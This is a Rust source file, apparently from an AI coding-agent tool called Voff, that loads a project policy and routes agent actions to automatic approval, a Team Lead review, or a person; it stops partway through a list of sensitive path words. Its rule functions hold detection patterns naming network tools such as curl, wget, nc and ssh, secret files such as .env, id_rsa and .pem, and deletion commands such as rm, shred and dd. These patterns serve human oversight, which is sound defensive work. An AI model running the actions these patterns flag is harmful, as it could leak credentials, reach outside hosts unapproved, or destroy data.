//! The project's own policy, read from `.voff/policy.json` in the workspace.
//!
//! The file is written by the user. `.voff` is a sensitive path, so the
//! model can neither read nor change it: nothing in it comes from a model.
//! It names the deterministic checks every patch passes before any review,
//! the size limit of one patch set, and the build and test commands that
//! run without a review.
//!
//! The rule table below decides who approves each proposed action:
//! automatic approval, the Team Lead's review, or a person. A person's
//! approval is never replaced by anything automatic. A patch is approved
//! automatically only when a project check covers every file it writes;
//! any other patch goes to the Team Lead (docs/project-policy.md).
use super::*;

/// Where the project policy lives, relative to the workspace root.
pub const PROJECT_POLICY_PATH: &str = ".voff/policy.json";
/// Placeholder in a check's arguments for the checked file.
pub const CHECKED_FILE: &str = "{file}";
const DEFAULT_MAX_PATCH_LINES: usize = 400;
const CHECK_TIMEOUT_SECONDS: u64 = 60;
/// A whole-project check compiles or type-checks the project.
const PROJECT_CHECK_TIMEOUT_SECONDS: u64 = 600;
/// Left out of a project check's private copy: version control and Voff's
/// own state.
const NOT_COPIED: &[&str] = &[".git", ".voff"];
/// Build caches a project check reuses from the working tree instead of a
/// copy: they are large, and `tsc` needs the installed packages.
const SHARED_CACHES: &[&str] = &["target", "node_modules"];
const CHECK_OUTPUT_CHARS: usize = 4_000;

fn default_max_patch_lines() -> usize {
    DEFAULT_MAX_PATCH_LINES
}

/// A command run before any review on every patch that changes a file
/// with one of its extensions.
///
/// With `{file}` in its arguments it judges one file: it runs on a private
/// copy of each proposed file (`node --check {file}`). Without it, it
/// judges the whole project: it runs at the root of a private copy of the
/// task's working tree with the whole patch set applied (`cargo check`,
/// `tsc --noEmit`).
#[derive(Clone, Debug, Eq, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PatchCheck {
    /// File extensions without the dot, e.g. `["js", "mjs"]`.
    pub extensions: Vec<String>,
    pub program: String,
    /// Arguments; `{file}` is replaced by the path of the proposed content.
    pub args: Vec<String>,
}

impl PatchCheck {
    /// Whether it judges the whole project rather than one file.
    #[must_use]
    pub fn whole_project(&self) -> bool {
        !self.args.iter().any(|arg| arg.contains(CHECKED_FILE))
    }

    fn covers(&self, path: &Path) -> bool {
        let extension = path
            .extension()
            .map(|extension| extension.to_string_lossy().into_owned())
            .unwrap_or_default();
        self.extensions.contains(&extension)
    }
}

/// Copy a working tree for a project check: everything but version
/// control and Voff's state, with build caches linked, not copied.
fn copy_working_tree(from: &Path, to: &Path) -> std::io::Result<()> {
    for entry in std::fs::read_dir(from)? {
        let entry = entry?;
        let name = entry.file_name();
        let name_text = name.to_string_lossy();
        let source = entry.path();
        let target = to.join(&name);
        let kind = entry.file_type()?;
        if NOT_COPIED.contains(&name_text.as_ref()) || kind.is_symlink() {
            continue;
        }
        if kind.is_dir() {
            if SHARED_CACHES.contains(&name_text.as_ref()) {
                #[cfg(unix)]
                std::os::unix::fs::symlink(&source, &target)?;
                continue;
            }
            std::fs::create_dir_all(&target)?;
            copy_working_tree(&source, &target)?;
        } else if kind.is_file() {
            std::fs::copy(&source, &target)?;
        }
    }
    Ok(())
}

/// The project's policy file.
#[derive(Clone, Debug, Eq, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProjectPolicy {
    /// Most changed lines (removed plus added) in one patch set.
    #[serde(default = "default_max_patch_lines")]
    pub max_patch_lines: usize,
    #[serde(default)]
    pub checks: Vec<PatchCheck>,
    /// Build and test commands that run without a review, each an exact
    /// argv. A final `"*"` allows any further arguments.
    #[serde(default)]
    pub allowed_commands: Vec<Vec<String>>,
    /// How unanswered blocking questions are escalated; the engine's
    /// defaults without it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub questions: Option<QuestionEscalation>,
    /// Build and test commands voff found in the project's own files for a
    /// language it does not know. They are not allowed: a person allows one
    /// by moving it to `allowed_commands`. Nothing a model writes reaches
    /// this file.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub suggested_commands: Vec<SuggestedCommand>,
    /// Packages a person allowed: a manifest change that only adds or
    /// changes these, from the registry and inside their version ranges,
    /// is not a dependency change. Nothing a model writes reaches this file.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub allowed_dependencies: Vec<crate::manifests::AllowedDependency>,
    /// Commands that may reach the network, each an argv as in
    /// `allowed_commands`. Every other process runs without it where the
    /// platform can isolate processes. This only opens the network; who
    /// approves the command is unchanged (a command that looks like network
    /// access still needs a person). Nothing a model writes reaches this
    /// file.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub network_commands: Vec<Vec<String>>,
}

/// A build or test command found in a project file, waiting for a person.
#[derive(Clone, Debug, Eq, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SuggestedCommand {
    pub argv: Vec<String>,
    /// Where it was found, e.g. `Makefile target test`.
    pub source: String,
}

/// Most seconds a blocking question may be set to wait: one day.
pub const MAX_QUESTION_TIMEOUT_SECONDS: u64 = 86_400;
/// Most hand-ons between agents before a person is asked.
pub const MAX_QUESTION_HANDOFFS: u32 = 10;

/// The escalation of an unanswered blocking question: how long it waits
/// before each hand-on, and how many hand-ons between agents (up to the
/// Planner, then the top Planner again) come before a person is asked as a
/// last resort.
#[derive(Clone, Copy, Debug, Eq, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct QuestionEscalation {
    #[serde(default = "default_question_timeout_seconds")]
    pub timeout_seconds: u64,
    #[serde(default = "default_question_handoffs")]
    pub handoffs: u32,
}

fn default_question_timeout_seconds() -> u64 {
    messages::DEFAULT_MESSAGE_TIMEOUT.as_secs()
}

fn default_question_handoffs() -> u32 {
    messages::DEFAULT_QUESTION_HANDOFFS
}

impl Default for ProjectPolicy {
    fn default() -> Self {
        Self {
            max_patch_lines: DEFAULT_MAX_PATCH_LINES,
            checks: Vec::new(),
            allowed_commands: Vec::new(),
            questions: None,
            suggested_commands: Vec::new(),
            allowed_dependencies: Vec::new(),
            network_commands: Vec::new(),
        }
    }
}

impl ProjectPolicy {
    /// Read the policy of the workspace at `root`; a missing file is the
    /// default policy, a malformed one is an error.
    pub fn load(root: &Path) -> Result<Self, EngineError> {
        let path = root.join(PROJECT_POLICY_PATH);
        let text = match std::fs::read_to_string(&path) {
            Ok(text) => text,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                return Ok(Self::default());
            }
            Err(error) => return Err(ToolError::Io(error).into()),
        };
        let policy: Self = serde_json::from_str(&text).map_err(|error| {
            EngineError::InvalidProjectPolicy(format!("{PROJECT_POLICY_PATH}: {error}"))
        })?;
        for check in &policy.checks {
            validate_process_argv(&check.program, &check.args).map_err(|error| {
                EngineError::InvalidProjectPolicy(format!(
                    "{PROJECT_POLICY_PATH}: check {}: {error}",
                    check.program
                ))
            })?;
            if check.extensions.is_empty() {
                return Err(EngineError::InvalidProjectPolicy(format!(
                    "{PROJECT_POLICY_PATH}: check {} names no extensions",
                    check.program
                )));
            }
        }
        if let Some(questions) = policy.questions {
            if questions.timeout_seconds > MAX_QUESTION_TIMEOUT_SECONDS {
                return Err(EngineError::InvalidProjectPolicy(format!(
                    "{PROJECT_POLICY_PATH}: questions.timeout_seconds is at most {MAX_QUESTION_TIMEOUT_SECONDS}"
                )));
            }
            if questions.handoffs > MAX_QUESTION_HANDOFFS {
                return Err(EngineError::InvalidProjectPolicy(format!(
                    "{PROJECT_POLICY_PATH}: questions.handoffs is at most {MAX_QUESTION_HANDOFFS}"
                )));
            }
        }
        for command in &policy.allowed_commands {
            let Some((program, args)) = command.split_first() else {
                return Err(EngineError::InvalidProjectPolicy(format!(
                    "{PROJECT_POLICY_PATH}: an allowed command is empty"
                )));
            };
            validate_process_argv(program, args).map_err(|error| {
                EngineError::InvalidProjectPolicy(format!(
                    "{PROJECT_POLICY_PATH}: allowed command {program}: {error}"
                ))
            })?;
        }
        Ok(policy)
    }

    /// Whether a project check covers this path.
    #[must_use]
    pub fn checks_path(&self, path: &Path) -> bool {
        let extension = path
            .extension()
            .map(|extension| extension.to_string_lossy().into_owned())
            .unwrap_or_default();
        self.checks
            .iter()
            .any(|check| check.extensions.contains(&extension))
    }

    /// Whether this exact argv is on the project's allow-list.
    #[must_use]
    pub fn allows_command(&self, argv: &[String]) -> bool {
        matches_any(&self.allowed_commands, argv)
    }

    /// Whether this argv may reach the network.
    #[must_use]
    pub fn allows_network(&self, argv: &[String]) -> bool {
        matches_any(&self.network_commands, argv)
    }
}

/// Whether `argv` matches one of `patterns` (a final `"*"` allows any
/// further arguments).
fn matches_any(patterns: &[Vec<String>], argv: &[String]) -> bool {
    patterns.iter().any(|allowed| match allowed.split_last() {
        Some((last, fixed)) if last == "*" => {
            argv.len() >= fixed.len() && argv[..fixed.len()] == *fixed
        }
        _ => allowed.as_slice() == argv,
    })
}

/// The default policy for the workspace at `root`, from the languages its
/// files show, or `None` when no known language is found.
///
/// File checks run on a private copy of one proposed file (`node --check`,
/// `ruff check`, `python3 -m py_compile`); whole-project checks
/// (`cargo check`, `tsc --noEmit`) run in a private copy of the task's
/// working tree with the patch applied, so they see the patch before it
/// is. They are also allow-listed, so a worker can run them after its
/// patch. A check is added only when its program is on `PATH`: a missing
/// program would fail every patch it covers.
#[must_use]
pub fn default_project_policy(root: &Path) -> Option<ProjectPolicy> {
    default_project_policy_with(root, &program_on_path)
}

fn default_project_policy_with(
    root: &Path,
    installed: &dyn Fn(&str) -> bool,
) -> Option<ProjectPolicy> {
    let has = |name: &str| root.join(name).is_file();
    let text = |name: &str| std::fs::read_to_string(root.join(name)).unwrap_or_default();
    let words = |items: &[&str]| items.iter().map(|item| (*item).to_owned()).collect();
    let mut policy = ProjectPolicy::default();
    let mut found = false;
    if has("Cargo.toml") {
        found = true;
        if installed("cargo") {
            policy.checks.push(PatchCheck {
                extensions: words(&["rs"]),
                program: "cargo".into(),
                args: words(&["check", "--quiet", "--all-targets"]),
            });
        }
        policy
            .allowed_commands
            .push(words(&["cargo", "check", "*"]));
        policy.allowed_commands.push(words(&["cargo", "test", "*"]));
    }
    if has("tsconfig.json") {
        found = true;
        if installed("npx") {
            policy.checks.push(PatchCheck {
                extensions: words(&["ts", "tsx", "mts", "cts"]),
                program: "npx".into(),
                args: words(&["--no-install", "tsc", "--noEmit"]),
            });
        }
        policy
            .allowed_commands
            .push(words(&["npx", "--no-install", "tsc", "--noEmit"]));
    }
    if has("package.json") || has("tsconfig.json") {
        found = true;
        if installed("node") {
            policy.checks.push(PatchCheck {
                extensions: words(&["js", "mjs", "cjs"]),
                program: "node".into(),
                args: words(&["--check", CHECKED_FILE]),
            });
        }
        if has("package.json") {
            policy.allowed_commands.push(words(&["npm", "test"]));
        }
    }
    if has("pyproject.toml") || has("requirements.txt") || has("setup.py") {
        found = true;
        let ruff_configured =
            has("ruff.toml") || has(".ruff.toml") || text("pyproject.toml").contains("[tool.ruff");
        if ruff_configured && installed("ruff") {
            policy.checks.push(PatchCheck {
                extensions: words(&["py"]),
                program: "ruff".into(),
                args: words(&["check", "--quiet", "--no-cache", CHECKED_FILE]),
            });
        } else if installed("python3") {
            policy.checks.push(PatchCheck {
                extensions: words(&["py"]),
                program: "python3".into(),
                args: words(&["-m", "py_compile", CHECKED_FILE]),
            });
        }
        policy
            .allowed_commands
            .push(words(&["python3", "-m", "pytest", "*"]));
    }
    let whole_project = |found: &mut bool,
                         policy: &mut ProjectPolicy,
                         extensions: &[&str],
                         program: &str,
                         args: &[&str],
                         allowed: &[&[&str]]| {
        *found = true;
        if installed(program) {
            policy.checks.push(PatchCheck {
                extensions: words(extensions),
                program: program.into(),
                args: words(args),
            });
        }
        for command in allowed {
            policy.allowed_commands.push(words(command));
        }
    };
    if has("go.mod") {
        // `go vet` type-checks the packages too; `go build` links them.
        whole_project(
            &mut found,
            &mut policy,
            &["go"],
            "go",
            &["vet", "./..."],
            &[
                &["go", "vet", "*"],
                &["go", "build", "*"],
                &["go", "test", "*"],
            ],
        );
        if installed("go") {
            policy.checks.push(PatchCheck {
                extensions: words(&["go"]),
                program: "go".into(),
                args: words(&["build", "./..."]),
            });
        }
    }
    let jvm = ["java", "kt", "kts"];
    if has("pom.xml") {
        // Offline: an allowed command never reaches the network.
        whole_project(
            &mut found,
            &mut policy,
            &jvm,
            "mvn",
            &["--offline", "--quiet", "compile"],
            &[
                &["mvn", "--offline", "--quiet", "compile"],
                &["mvn", "--offline", "--quiet", "test", "*"],
            ],
        );
    } else if [
        "build.gradle",
        "build.gradle.kts",
        "settings.gradle",
        "settings.gradle.kts",
    ]
    .iter()
    .any(|name| has(name))
    {
        whole_project(
            &mut found,
            &mut policy,
            &jvm,
            "gradle",
            &["--offline", "--quiet", "classes"],
            &[
                &["gradle", "--offline", "--quiet", "classes"],
                &["gradle", "--offline", "--quiet", "test", "*"],
            ],
        );
    }
    if has("pubspec.yaml") {
        let pubspec = text("pubspec.yaml");
        if pubspec.contains("sdk: flutter") || pubspec.contains("flutter:") {
            whole_project(
                &mut found,
                &mut policy,
                &["dart"],
                "flutter",
                &["analyze", "--no-pub"],
                &[
                    &["flutter", "analyze", "--no-pub"],
                    &["flutter", "test", "--no-pub", "*"],
                ],
            );
        } else {
            whole_project(
                &mut found,
                &mut policy,
                &["dart"],
                "dart",
                &["analyze"],
                &[&["dart", "analyze"], &["dart", "test", "*"]],
            );
        }
    }
    let root_files = std::fs::read_dir(root)
        .map(|entries| {
            entries
                .filter_map(Result::ok)
                .map(|entry| entry.file_name().to_string_lossy().into_owned())
                .collect::<Vec<_>>()
        })
        .unwrap_or_default();
    let has_extension = |extension: &str| root_files.iter().any(|name| name.ends_with(extension));
    if has_extension(".csproj") || has_extension(".sln") || has_extension(".fsproj") {
        whole_project(
            &mut found,
            &mut policy,
            &["cs", "fs"],
            "dotnet",
            &["build", "--no-restore", "--nologo"],
            &[
                &["dotnet", "build", "--no-restore", "*"],
                &["dotnet", "test", "--no-restore", "*"],
            ],
        );
    }
    if has("Package.swift") {
        whole_project(
            &mut found,
            &mut policy,
            &["swift"],
            "swift",
            &["build", "--disable-automatic-resolution"],
            &[
                &["swift", "build", "--disable-automatic-resolution", "*"],
                &["swift", "test", "--disable-automatic-resolution", "*"],
            ],
        );
    }
    if has("composer.json") || has_extension(".php") {
        found = true;
        if installed("php") {
            policy.checks.push(PatchCheck {
                extensions: words(&["php"]),
                program: "php".into(),
                args: words(&["-l", CHECKED_FILE]),
            });
        }
        if has("composer.json") {
            policy.allowed_commands.push(words(&["composer", "test"]));
        }
    }
    if has("Gemfile") || has("Rakefile") || has_extension(".gemspec") {
        found = true;
        if installed("ruby") {
            policy.checks.push(PatchCheck {
                extensions: words(&["rb"]),
                program: "ruby".into(),
                args: words(&["-c", CHECKED_FILE]),
            });
        }
        policy
            .allowed_commands
            .push(words(&["bundle", "exec", "rake", "*"]));
    }
    if has("CMakeLists.txt") {
        // Configuring checks the build files; compiling needs the
        // project's own build directory, which a person runs.
        whole_project(
            &mut found,
            &mut policy,
            &["c", "h", "cc", "cpp", "cxx", "hh", "hpp", "hxx", "cmake"],
            "cmake",
            &["-S", ".", "-B", ".voff-cmake-check"],
            &[
                &["cmake", "-S", ".", "-B", "build"],
                &["cmake", "--build", "build", "*"],
                &["ctest", "--test-dir", "build", "*"],
            ],
        );
    }
    if !found {
        policy.suggested_commands = suggested_commands(root);
        found = !policy.suggested_commands.is_empty();
    }
    found.then_some(policy)
}

/// Build and test commands a project's own files name, for a language voff
/// has no defaults for: Makefile targets, package.json scripts and the
/// `run:` steps of CI workflows. They only become allowed when a person
/// moves them to `allowed_commands`.
fn suggested_commands(root: &Path) -> Vec<SuggestedCommand> {
    const VERBS: &[&str] = &["build", "test", "check", "lint", "compile", "verify"];
    let mut found = Vec::<SuggestedCommand>::new();
    let mut add = |argv: Vec<String>, source: String| {
        let valid = argv
            .split_first()
            .is_some_and(|(program, args)| validate_process_argv(program, args).is_ok());
        if valid && !found.iter().any(|known| known.argv == argv) && found.len() < 16 {
            found.push(SuggestedCommand { argv, source });
        }
    };
    for name in ["Makefile", "makefile", "GNUmakefile"] {
        let Ok(text) = std::fs::read_to_string(root.join(name)) else {
            continue;
        };
        for line in text.lines() {
            let Some((target, _)) = line.split_once(':') else {
                continue;
            };
            if target.starts_with(['\t', ' ', '.', '#']) || target.contains(['=', '$', ' ']) {
                continue;
            }
            if VERBS
                .iter()
                .any(|verb| target == *verb || target.starts_with(&format!("{verb}-")))
            {
                add(
                    vec!["make".into(), target.into()],
                    format!("{name} target {target}"),
                );
            }
        }
    }
    if let Ok(text) = std::fs::read_to_string(root.join("package.json"))
        && let Ok(json) = serde_json::from_str::<serde_json::Value>(&text)
        && let Some(scripts) = json.get("scripts").and_then(serde_json::Value::as_object)
    {
        for script in scripts.keys() {
            if VERBS
                .iter()
                .any(|verb| script == verb || script.starts_with(&format!("{verb}:")))
            {
                add(
                    vec!["npm".into(), "run".into(), script.clone()],
                    format!("package.json script {script}"),
                );
            }
        }
    }
    let workflows = root.join(".github/workflows");
    let mut files = std::fs::read_dir(&workflows)
        .map(|entries| {
            entries
                .filter_map(Result::ok)
                .map(|e| e.path())
                .collect::<Vec<_>>()
        })
        .unwrap_or_default();
    files.sort();
    files.extend([root.join(".gitlab-ci.yml")]);
    for file in files {
        let Ok(text) = std::fs::read_to_string(&file) else {
            continue;
        };
        let shown = file
            .strip_prefix(root)
            .unwrap_or(&file)
            .display()
            .to_string();
        for line in text.lines() {
            let line = line.trim().trim_start_matches("- ");
            let Some(command) = line
                .strip_prefix("run:")
                .or_else(|| line.strip_prefix("script:"))
                .map(str::trim)
            else {
                continue;
            };
            // One plain command: no shell syntax, no secrets or variables.
            if command.is_empty()
                || command.contains(['|', '&', ';', '>', '<', '$', '`', '\'', '"', '='])
            {
                continue;
            }
            let argv = command
                .split_whitespace()
                .map(str::to_owned)
                .collect::<Vec<_>>();
            if argv.iter().any(|arg| VERBS.contains(&arg.as_str())) {
                add(argv, format!("{shown} step"));
            }
        }
    }
    found
}

fn program_on_path(program: &str) -> bool {
    std::env::var_os("PATH").is_some_and(|paths| {
        std::env::split_paths(&paths).any(|directory| directory.join(program).is_file())
    })
}

/// Write the default policy to `.voff/policy.json` when the workspace has
/// none. An existing file is never changed, and a symlinked `.voff` or
/// policy file is refused. Returns the written path, or `None` when a
/// policy already exists or no known language was found.
pub fn write_default_project_policy(root: &Path) -> Result<Option<PathBuf>, EngineError> {
    let Some(policy) = default_project_policy(root) else {
        return Ok(None);
    };
    write_project_policy_if_absent(root, &policy)
}

fn write_project_policy_if_absent(
    root: &Path,
    policy: &ProjectPolicy,
) -> Result<Option<PathBuf>, EngineError> {
    let path = root.join(PROJECT_POLICY_PATH);
    let directory = path.parent().ok_or(ToolError::OutsideWorkspace)?;
    match std::fs::symlink_metadata(directory) {
        Ok(metadata) if metadata.is_dir() && !metadata.file_type().is_symlink() => {}
        Ok(_) => return Err(ToolError::SensitivePath.into()),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            std::fs::create_dir_all(directory).map_err(ToolError::Io)?;
        }
        Err(error) => return Err(ToolError::Io(error).into()),
    }
    let mut text = serde_json::to_string_pretty(policy)
        .map_err(|error| EngineError::InvalidProjectPolicy(error.to_string()))?;
    text.push('\n');
    // `create_new` refuses an existing file and a symlink in its place.
    let mut file = match std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(&path)
    {
        Ok(file) => file,
        Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => return Ok(None),
        Err(error) => return Err(ToolError::Io(error).into()),
    };
    std::io::Write::write_all(&mut file, text.as_bytes()).map_err(ToolError::Io)?;
    Ok(Some(path))
}

/// Project files that configure the checks: a check's verdict depends on
/// them as much as on the patched files.
pub const CHECK_CONFIGURATION: &[&str] = &[
    "Cargo.toml",
    "Cargo.lock",
    "rust-toolchain",
    "rust-toolchain.toml",
    "clippy.toml",
    ".clippy.toml",
    "rustfmt.toml",
    ".rustfmt.toml",
    "package.json",
    "package-lock.json",
    "pnpm-lock.yaml",
    "yarn.lock",
    "tsconfig.json",
    "jsconfig.json",
    ".eslintrc",
    ".eslintrc.json",
    ".eslintrc.js",
    "eslint.config.js",
    "eslint.config.mjs",
    ".prettierrc",
    "pyproject.toml",
    "ruff.toml",
    ".ruff.toml",
    "setup.cfg",
    "setup.py",
    "requirements.txt",
    "mypy.ini",
    "tox.ini",
];

/// Digest of the check configuration at the root of a working tree. A
/// missing file is part of the digest too, so adding one counts as a
/// change.
pub(super) fn configuration_digest(root: &Path) -> String {
    use sha2::{Digest, Sha256};
    let mut hasher = Sha256::new();
    for name in CHECK_CONFIGURATION {
        hasher.update(name.as_bytes());
        match std::fs::read(root.join(name)) {
            Ok(bytes) => {
                hasher.update([1]);
                hasher.update(u64::try_from(bytes.len()).unwrap_or(u64::MAX).to_le_bytes());
                hasher.update(bytes);
            }
            Err(_) => hasher.update([0]),
        }
    }
    format!("{:x}", hasher.finalize())
}

/// Verdicts of project checks run before the approval lock, by the exact
/// files they judged and the configuration they ran under.
#[derive(Default)]
pub(super) struct EarlyChecks {
    verdicts: Vec<(CheckedFiles, String, Option<String>)>,
}

impl EarlyChecks {
    /// The early verdict for these proposals, if they are the ones it
    /// judged: same paths, same proposed content, the workspace files still
    /// have the digests they had then, and so does the check
    /// configuration. `None` means check again.
    pub(super) fn verdict_for(
        &self,
        proposals: &[PatchProposal],
        configuration: &str,
    ) -> Option<Option<String>> {
        let key = checked_key(proposals);
        self.verdicts
            .iter()
            .find(|(judged, judged_configuration, _)| {
                *judged == key && judged_configuration == configuration
            })
            .map(|(_, _, verdict)| verdict.clone())
    }
}

/// Each judged file: its path, the digest of its workspace content and
/// the proposed content.
type CheckedFiles = Vec<(PathBuf, String, String)>;

fn checked_key(proposals: &[PatchProposal]) -> CheckedFiles {
    proposals
        .iter()
        .map(|proposal| {
            (
                proposal.path.clone(),
                proposal.base_digest.clone(),
                proposal.replacement.clone(),
            )
        })
        .collect()
}

/// Who approves a proposed action.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum Route {
    /// Approved without a review.
    Automatic,
    /// Reviewed by the Team Lead.
    LeadReview,
    /// Approved only by a person; nothing automatic may approve it.
    Person,
}

/// What the rules look at in a proposed action. The engine fills it from
/// the approval and the workspace; the model's own claims are not used.
#[derive(Clone, Debug, Default)]
pub struct ActionFacts {
    pub action: String,
    /// Paths a patch writes.
    pub paths: Vec<PathBuf>,
    /// The patch empties an existing file.
    pub empties_file: bool,
    /// Every file of the patch is covered by a project check, which it
    /// passed before its approval was asked.
    pub checked: bool,
    /// A process's argv.
    pub argv: Vec<String>,
    /// The process is on the project's allow-list.
    pub allow_listed: bool,
    /// The action's arguments could not be read; it goes to a person.
    pub unreadable: bool,
    /// A plan amendment drops or changes a gate check of a milestone that
    /// has started.
    pub weakens_gates: bool,
    /// A root's completion whose work was all delegated, each part
    /// reviewed, checked by Voff against its criteria and gates.
    pub delegated_acceptance: bool,
    /// Manifests the patch writes whose dependency fields were read and
    /// change nothing a person must approve. A manifest not listed here is
    /// a dependency change.
    pub clean_manifests: Vec<PathBuf>,
    /// What makes the patch a dependency change, file by file (e.g.
    /// `package.json adds express ^4.18.2 to dependencies`).
    pub dependency_causes: Vec<String>,
    /// The packages behind those causes, as `file package` (or `file` when
    /// it could not be read): what a person's denial was about.
    pub dependency_names: Vec<String>,
}

const DEPENDENCY_MANIFESTS: &[&str] = &[
    "package.json",
    "package-lock.json",
    "npm-shrinkwrap.json",
    "yarn.lock",
    "pnpm-lock.yaml",
    "Cargo.toml",
    "Cargo.lock",
    "requirements.txt",
    "requirements-dev.txt",
    "pyproject.toml",
    "poetry.lock",
    "Pipfile",
    "Pipfile.lock",
    "go.mod",
    "go.sum",
    "Gemfile",
    "Gemfile.lock",
    "composer.json",
    "composer.lock",
    "build.gradle",
    "pom.xml",
];

fn file_name(path: &Path) -> String {
    path.file_name()
        .map(|name| name.to_string_lossy().into_owned())
        .unwrap_or_default()
}

fn writes_outside_workspace(facts: &ActionFacts) -> bool {
    facts.paths.iter().any(|path| {
        path.is_absolute()
            || path
                .components()
                .any(|component| matches!(component, std::path::Component::ParentDir))
    })
}

fn touches_secrets(facts: &ActionFacts) -> bool {
    let secret_path = facts.paths.iter().any(|path| {
        let name = file_name(path).to_ascii_lowercase();
        name == ".env"
            || name.starts_with(".env.")
            || name.ends_with(".pem")
            || name.ends_with(".key")
            || name.starts_with("id_rsa")
            || name.starts_with("id_ed25519")
            || name.contains("credential")
            || name.contains("secret")
    });
    let secret_argument = facts.argv.iter().skip(1).any(|arg| {
        let upper = arg.to_ascii_uppercase();
        arg.contains('=')
            && [
                "TOKEN",
                "SECRET",
                "PASSWORD",
                "API_KEY",
                "APIKEY",
                "PRIVATE_KEY",
            ]
            .iter()
            .any(|word| upper.split('=').next().unwrap_or_default().contains(word))
    });
    secret_path || secret_argument
}

fn changes_dependencies(facts: &ActionFacts) -> bool {
    let manifest = facts.paths.iter().any(|path| {
        DEPENDENCY_MANIFESTS.contains(&file_name(path).as_str())
            && !facts.clean_manifests.contains(path)
    });
    let words = facts.argv.iter().map(String::as_str).collect::<Vec<_>>();
    let command = matches!(
        words.as_slice(),
        [
            "npm" | "pnpm",
            "install" | "i" | "add" | "update" | "uninstall" | "remove",
            ..
        ] | ["yarn", "add" | "remove" | "upgrade" | "install", ..]
            | ["cargo", "add" | "remove" | "update" | "install", ..]
            | [
                "pip" | "pip3" | "uv" | "poetry",
                "install" | "add" | "uninstall" | "remove",
                ..
            ]
            | ["go", "get" | "install", ..]
            | ["gem" | "bundle", "install" | "add" | "update", ..]
    );
    manifest || command
}

fn uses_network(facts: &ActionFacts) -> bool {
    let words = facts.argv.iter().map(String::as_str).collect::<Vec<_>>();
    let program = matches!(
        words.first().copied().unwrap_or_default(),
        "curl" | "wget" | "ssh" | "scp" | "sftp" | "rsync" | "nc" | "ncat" | "telnet" | "ftp"
    );
    let subcommand = matches!(
        words.as_slice(),
        [
            "git",
            "push" | "pull" | "fetch" | "clone" | "remote" | "submodule",
            ..
        ] | ["npm" | "pnpm" | "yarn", "publish" | "login", ..]
            | ["cargo", "publish" | "login", ..]
            | ["docker", "push" | "pull" | "login", ..]
            | ["gh", ..]
    );
    let url = facts
        .argv
        .iter()
        .any(|arg| arg.contains("://") && !arg.starts_with("file://"));
    program || subcommand || url
}

fn deletes(facts: &ActionFacts) -> bool {
    let words = facts.argv.iter().map(String::as_str).collect::<Vec<_>>();
    let command = matches!(
        words.as_slice(),
        ["rm" | "rmdir" | "unlink" | "shred" | "truncate" | "dd", ..]
            | ["git", "rm" | "clean" | "reset" | "checkout" | "restore", ..]
    ) || words.contains(&"-delete");
    facts.empties_file || command
}

type Rule = (&'static str, fn(&ActionFacts) -> bool, Route);

/// The rule table, first match wins. Every person-only rule comes first,
/// so no later rule can approve what a person must decide.
pub const RULES: &[Rule] = &[
    (
        "person: unreadable action",
        |facts| facts.unreadable,
        Route::Person,
    ),
    (
        "person: writes outside the workspace",
        writes_outside_workspace,
        Route::Person,
    ),
    ("person: secrets", touches_secrets, Route::Person),
    (
        "person: dependency change",
        changes_dependencies,
        Route::Person,
    ),
    ("person: network access", uses_network, Route::Person),
    ("person: deletion", deletes, Route::Person),
    (
        "person: repository setup or delivery to the user's branch",
        |facts| {
            matches!(
                facts.action.as_str(),
                "workspace.git_init" | "workspace.deliver"
            )
        },
        Route::Person,
    ),
    (
        "person: removes or changes a gate check of a started milestone",
        |facts| facts.weakens_gates,
        Route::Person,
    ),
    (
        "automatic: task start authority",
        |facts| {
            matches!(
                facts.action.as_str(),
                "file.read" | "task.delegate" | "task.plan" | "plan.amend" | "review.request"
            )
        },
        Route::Automatic,
    ),
    // Deliberately narrow: a patch is automatic only when a project check
    // covers every one of its files, so it passed a check of its own.
    // Ownership and the size limit say where a change goes and how big it
    // is, not whether it is valid, so a patch with an unchecked file goes
    // to the Team Lead (the next patch rule). Without a policy file there
    // are no checks, and every patch is reviewed. See
    // docs/project-policy.md.
    (
        "automatic: owned patch that passed the project's checks",
        |facts| facts.action == "file.patch" && facts.checked,
        Route::Automatic,
    ),
    (
        "automatic: allow-listed build or test command",
        |facts| facts.action == "process.test" && facts.allow_listed,
        Route::Automatic,
    ),
    (
        "lead: patch no project check covers",
        |facts| facts.action == "file.patch",
        Route::LeadReview,
    ),
    (
        "automatic: root acceptance of reviewed delegated work, checked against its criteria and gates",
        |facts| facts.action == "task.complete" && facts.delegated_acceptance,
        Route::Automatic,
    ),
    (
        "lead: completion with its full diff and evidence",
        |facts| facts.action == "task.complete",
        Route::LeadReview,
    ),
    (
        "lead: command outside the allow-list",
        |facts| facts.action == "process.test",
        Route::LeadReview,
    ),
];

/// The category of the person-only rule an action meets, if it meets
/// one. A question or an assumption that refers to such an action is a
/// person's call whatever category its sender gave it.
#[must_use]
pub fn person_category(facts: &ActionFacts) -> Option<ActionCategory> {
    let (route, rule) = route(facts);
    (route == Route::Person).then(|| rule_category(rule))
}

/// The category of a person-only rule. Rules without a category of their
/// own (an action Voff cannot read or does not know, repository setup,
/// weakening a started milestone's gates) count as irreversible changes.
pub(super) fn rule_category(rule: &str) -> ActionCategory {
    match rule {
        "person: writes outside the workspace" => ActionCategory::OutsideWorkspace,
        "person: secrets" => ActionCategory::Secrets,
        "person: dependency change" => ActionCategory::Dependency,
        "person: network access" => ActionCategory::Network,
        "person: deletion" => ActionCategory::Deletion,
        "person: repository setup or delivery to the user's branch" => ActionCategory::Deploy,
        _ => ActionCategory::Irreversible,
    }
}

/// Words in a path component that make the path security-sensitive.
const SENSITIVE_PATH_WORDS: &[&str] = &[
    "auth",
    "secur",
    "secret",
    "credential",
    "passw",
    "crypt",
    "oauth",
    "jwt",
    "login",
    "permission",
    "token",
    "ssl",
    "tls",
    "cert",
